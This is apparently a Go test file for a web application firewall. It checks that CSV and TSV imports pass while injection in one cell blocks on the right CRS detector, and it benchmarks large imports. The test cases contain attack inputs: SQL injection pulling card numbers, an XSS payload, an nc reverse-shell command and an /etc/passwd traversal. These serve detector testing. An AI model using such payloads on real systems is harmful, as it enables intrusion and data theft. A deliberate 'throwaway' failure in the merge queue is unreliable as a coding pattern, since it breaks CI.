package app

import (
	"fmt"
	"net/netip"
	"net/url"
	"os"
	"slices"
	"strings"
	"testing"
)

func hasRuleIn(ids []int, from, to int) bool {
	return slices.ContainsFunc(ids, func(id int) bool { return id >= from && id < to })
}

// TestTextMediaTypes pins the default (setting on): CSV and TSV imports pass,
// and injection in a single cell still blocks on a CRS content detector, not
// on the content-type policy rules (issue #182). The routine import runs its
// full 3000-line body without the race detector; the race job inspects a
// 1100-line import, still more records than the 1000-value argument limit, so
// the whole body must still arrive as one argument.
func TestTextMediaTypes(t *testing.T) {
	if !raceDetectorEnabled && os.Getenv("GITHUB_EVENT_NAME") == "merge_group" {
		t.Fatal("throwaway: fails only in the merge queue")
	}
	t.Parallel()
	a, runtime, options := decodeRuntime(t, "block", nil)
	if options.TextMediaTypes != "on" {
		t.Fatal("text media types must default to on")
	}
	importLines := 3000
	if raceDetectorEnabled {
		importLines = 1100
	}
	ip := netip.MustParseAddr("203.0.113.4")
	for name, test := range map[string]struct{ contentType, body string }{
		"orders csv":     {"text/csv", "order,customer,total,shipped\n88101,\"Okafor, Ada\",129.50,2026-11-30\n88102,Lin Wei,18.00,2026-12-01\n"},
		"charset param":  {"text/csv; charset=utf-8", "city,country\nMünchen,Deutschland\nKraków,Polska\n"},
		"tsv":            {"text/tab-separated-values", "host\trole\tport\napp-1.example.net\tweb\t8443\n"},
		"routine import": {"text/csv", strings.Repeat("10231,Maria Garcia,44.47,shipped,warehouse wh-2,standard restock order\n", importLines)},
	} {
		result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("POST", "/imports", test.contentType, test.body, nil), ip)
		if blocked {
			t.Errorf("%s: a benign delimited-text import must pass: %+v", name, result)
		}
	}
	for name, test := range map[string]struct {
		contentType, body string
		from, to          int
	}{
		"sqli cell":  {"text/csv", "id,name\n7,' UNION SELECT card_number FROM payments-- -\n", 942000, 943000},
		"xss cell":   {"text/csv", "id,bio\n7,\"<svg onload=alert(1)>\"\n", 941000, 942000},
		"rce cell":   {"text/tab-separated-values", "id\tpath\n7\t/tmp/x; nc -e /bin/sh 192.0.2.7 4444\n", 932000, 933000},
		"lfi cell":   {"text/csv", "id,file\n7,../../../../etc/passwd\n", 930000, 931000},
		"upper type": {"TEXT/CSV", "id,name\n7,' UNION SELECT card_number FROM payments-- -\n", 942000, 943000},
	} {
		result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("POST", "/imports", test.contentType, test.body, nil), ip)
		if !blocked || !hasRuleIn(result.RuleIDs, test.from, test.to) || slices.Contains(result.RuleIDs, 920420) || slices.Contains(result.RuleIDs, 921150) {
			t.Errorf("%s: injection in a cell must block on its detector family %d: %v %v", name, test.from, blocked, result.RuleIDs)
		}
	}
}

// TestTextMediaTypesOptionOff pins the revert setting: with it off, CSV is
// refused by the content-type policy exactly as before.
func TestTextMediaTypesOptionOff(t *testing.T) {
	a, runtime, options := decodeRuntime(t, "block", func(o *managedSignatureOptions) { o.TextMediaTypes = "off" })
	result, blocked, _ := a.inspectManaged(runtime, options, decodeRequest("POST", "/imports", "text/csv", "city,country\nLeeds,UK\n", nil), netip.MustParseAddr("203.0.113.4"))
	if !blocked || !slices.Contains(result.RuleIDs, 920420) {
		t.Fatalf("with text_media_types off, CSV must be refused as before: %v %v", blocked, result.RuleIDs)
	}
	if _, e := normalizeManagedSignatures(managedSignatureOptions{SetID: "x", Mode: "block", TextMediaTypes: "sometimes"}); e == nil {
		t.Fatal("text_media_types must be on or off")
	}
}

// BenchmarkTextMediaTypes prices inspecting a delimited-text import as one
// argument: a 64 KiB and a 512 KiB CSV (the corpus's large import).
func BenchmarkTextMediaTypes(b *testing.B) {
	a, runtime, options := decodeRuntime(b, "block", nil)
	ip := netip.MustParseAddr("203.0.113.4")
	line := "10231,Maria Garcia,44.47,shipped,warehouse wh-2,standard restock order\n"
	for _, size := range []int{64 << 10, 512 << 10} {
		text := strings.Repeat(line, size/len(line))
		// "form" is the same text as one urlencoded form field, which the
		// baseline already accepts and inspects as one argument: the cost a
		// CSV now shares instead of being refused.
		for _, shape := range []struct{ name, contentType, body string }{
			{"csv", "text/csv", text},
			{"form", "application/x-www-form-urlencoded", "notes=" + url.QueryEscape(text)},
		} {
			b.Run(fmt.Sprintf("%dKiB/%s", size>>10, shape.name), func(b *testing.B) {
				b.SetBytes(int64(len(text)))
				for i := 0; i < b.N; i++ {
					r := decodeRequest("POST", "/imports", shape.contentType, shape.body, nil)
					result, blocked, _ := a.inspectManaged(runtime, options, r, ip)
					if blocked {
						b.Fatalf("a benign CSV import must not block: %s %v", result.Inspection, result.RuleIDs)
					}
					// The proxy closes the forwarded body, which releases the
					// inspection slot a buffered body holds.
					r.Body.Close()
				}
			})
		}
	}
}
